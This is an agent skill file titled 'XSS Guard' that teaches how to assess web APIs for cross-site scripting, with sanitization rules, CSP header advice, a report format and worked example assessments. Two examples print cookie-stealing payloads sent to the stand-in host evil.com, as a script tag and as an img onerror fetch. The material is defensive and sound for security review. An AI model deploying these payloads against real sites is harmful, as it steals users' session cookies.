---
name: xss-guard
description: Prevents Cross-Site Scripting (XSS) vulnerabilities in agent-facing APIs. Validates input sanitization, output encoding, and Content Security Policy. Use when building web interfaces or APIs that render user-provided or agent-generated content.
license: MIT
metadata:
  author: ai-security-guard
  version: "1.0.0"
  homepage: https://aisecurityguard.io
  owasp_category: ASI01
---

# XSS Guard

> **⚠️ Code Examples Disclaimer:** The code in this document is for informational and educational purposes. Review, test, and adapt before production use.

A Cross-Site Scripting prevention skill for agent-facing web applications and APIs.

## Purpose

When your agent serves web interfaces, renders HTML responses, or displays content from multiple sources, use this skill to prevent XSS vulnerabilities. Agents are particularly attractive XSS targets because they often have elevated permissions and process data from many sources.

## Usage

Pass your content handling code or configuration for XSS vulnerability assessment.

**Example prompt:**
```
Check this code for XSS vulnerabilities.

Endpoint: GET /agent/response
Input source: User query parameter
Output format: HTML response
Sanitization: None currently
Template engine: f-string interpolation
```

## Validation Framework

When checking for XSS vulnerabilities, examine these areas:

### 1. Input Sources

**All input is potentially hostile:**
- User form submissions
- URL query parameters
- HTTP headers (User-Agent, Referer)
- Cookies
- External API responses
- Database content (stored XSS)
- File uploads
- Agent-generated content (may contain injected payloads)

### 2. Dangerous Output Contexts

**HTML body:**
```html
<div>USER_INPUT_HERE</div>
<!-- Escape: < > & " ' -->
```

**HTML attributes:**
```html
<input value="USER_INPUT_HERE">
<!-- Escape quotes, use strict attribute encoding -->
```

**JavaScript context:**
```javascript
var data = "USER_INPUT_HERE";
// Escape: \ ' " newlines, or use JSON encoding
```

**URL context:**
```html
<a href="USER_INPUT_HERE">
<!-- Validate URL scheme, encode special characters -->
```

**CSS context:**
```css
.class { background: USER_INPUT_HERE; }
/* Validate against expression(), url(), and escapes */
```

### 3. Sanitization Requirements

**Input sanitization:**
- Strip or encode HTML tags
- Use allowlist of safe tags if HTML needed
- Remove event handlers (onclick, onerror, etc.)
- Neutralize javascript: and data: URLs

**Output encoding:**
- HTML entity encoding for body content
- Attribute encoding for attribute values
- JavaScript encoding for script contexts
- URL encoding for URL parameters
- CSS encoding for style contexts

### 4. Content Security Policy (CSP)

**Recommended headers:**
```
Content-Security-Policy:
  default-src 'self';
  script-src 'self';
  style-src 'self' 'unsafe-inline';
  img-src 'self' data: https:;
  connect-src 'self' https://api.trusted.com;
  frame-ancestors 'none';
```

**CSP requirements:**
- No `'unsafe-inline'` for scripts
- No `'unsafe-eval'`
- Explicit allowlist for external resources
- Report-uri for violation monitoring

## Validation Report Format

```
XSS VULNERABILITY ASSESSMENT
============================
Endpoint: [path]
Input Sources: [list]
Output Format: [HTML/JSON/etc.]
Verdict: [SECURE / VULNERABLE / NEEDS_IMPROVEMENT]

INPUT HANDLING:
[PASS/FAIL] - [sanitization present / missing]

OUTPUT ENCODING:
[PASS/FAIL] - [proper encoding / raw output]

CSP HEADERS:
[PASS/FAIL] - [strict policy / missing / weak]

VULNERABILITIES FOUND:
[List specific XSS vectors]

RECOMMENDATIONS:
[Specific fixes with code examples]
```

## Verdict Guidelines

- **SECURE**: Proper sanitization, encoding, and CSP in place
- **VULNERABLE**: Raw output of user input, missing encoding
- **NEEDS_IMPROVEMENT**: Partial protection, missing defense in depth

## Example Assessments

### Example 1: Reflected XSS
```
Code:
@app.get("/search")
def search(q: str):
    return f"<html><body>Results for: {q}</body></html>"

Verdict: VULNERABLE

INPUT HANDLING: FAIL
- No sanitization of query parameter

OUTPUT ENCODING: FAIL
- Raw string interpolation into HTML

ATTACK VECTOR:
/search?q=<script>document.location='https://evil.com/steal?c='+document.cookie</script>

RECOMMENDATION:
Use html.escape() or template engine with auto-escaping:
```python
import html
return f"<html><body>Results for: {html.escape(q)}</body></html>"
```
```

### Example 2: Stored XSS via Agent Content
```
Code:
# Agent retrieves document, displays in UI
doc_content = agent.fetch_document(url)
return render_template("display.html", content=doc_content)

Template (display.html):
<div class="content">{{ content | safe }}</div>

Verdict: VULNERABLE

INPUT HANDLING: FAIL
- External document content not sanitized

OUTPUT ENCODING: FAIL
- "| safe" filter bypasses auto-escaping

ATTACK VECTOR:
Malicious document contains:
<img src=x onerror="fetch('https://evil.com/'+document.cookie)">

RECOMMENDATION:
1. Sanitize external content before storage
2. Remove "| safe" filter
3. Use allowlisted HTML sanitizer if formatting needed:
```python
import nh3
safe_content = nh3.clean(doc_content, tags={'p', 'br', 'b', 'i'})
```
Note: Use `nh3` (Rust-based, fast). The `bleach` library was deprecated in 2023.
```

### Example 3: Secure Implementation
```
Code:
from markupsafe import escape
from fastapi import FastAPI
from fastapi.responses import Response
import nh3

app = FastAPI()

@app.get("/agent/response")
def agent_response(query: str):
    # Sanitize input (strip all HTML)
    clean_query = nh3.clean(query)

    # Process with agent
    result = agent.process(clean_query)

    # Encode output
    safe_result = escape(result)

    response = Response(
        content=f"<html><body>{safe_result}</body></html>",
        media_type="text/html"
    )

    # Add CSP header
    response.headers['Content-Security-Policy'] = "default-src 'self'"

    return response

Verdict: SECURE

All checks pass:
- Input sanitized with nh3 (strips all HTML by default)
- Output encoded with escape()
- CSP header prevents inline scripts
```

## Agent-Specific Considerations

AI agents introduce unique XSS risks:

1. **Multi-source content**: Agents aggregate data from many sources—sanitize ALL of it
2. **Generated HTML**: LLMs may generate HTML with embedded scripts
3. **Markdown rendering**: Markdown can contain raw HTML—sanitize before rendering
4. **Code display**: Syntax highlighting must escape code content
5. **Tool outputs**: Tool results may contain malicious content

## Limitations

This skill identifies common XSS patterns. It cannot:
- Detect all DOM-based XSS
- Analyze complex client-side JavaScript
- Find mutation XSS or encoding bypass tricks
- Test actual runtime behavior

Combine with automated scanning tools and regular security testing.

---

## About

Part of the [AI Agent Security Action Pack](https://aisecurityguard.io/action-pack). For comprehensive agent security, see [AI Security Guard](https://aisecurityguard.io).
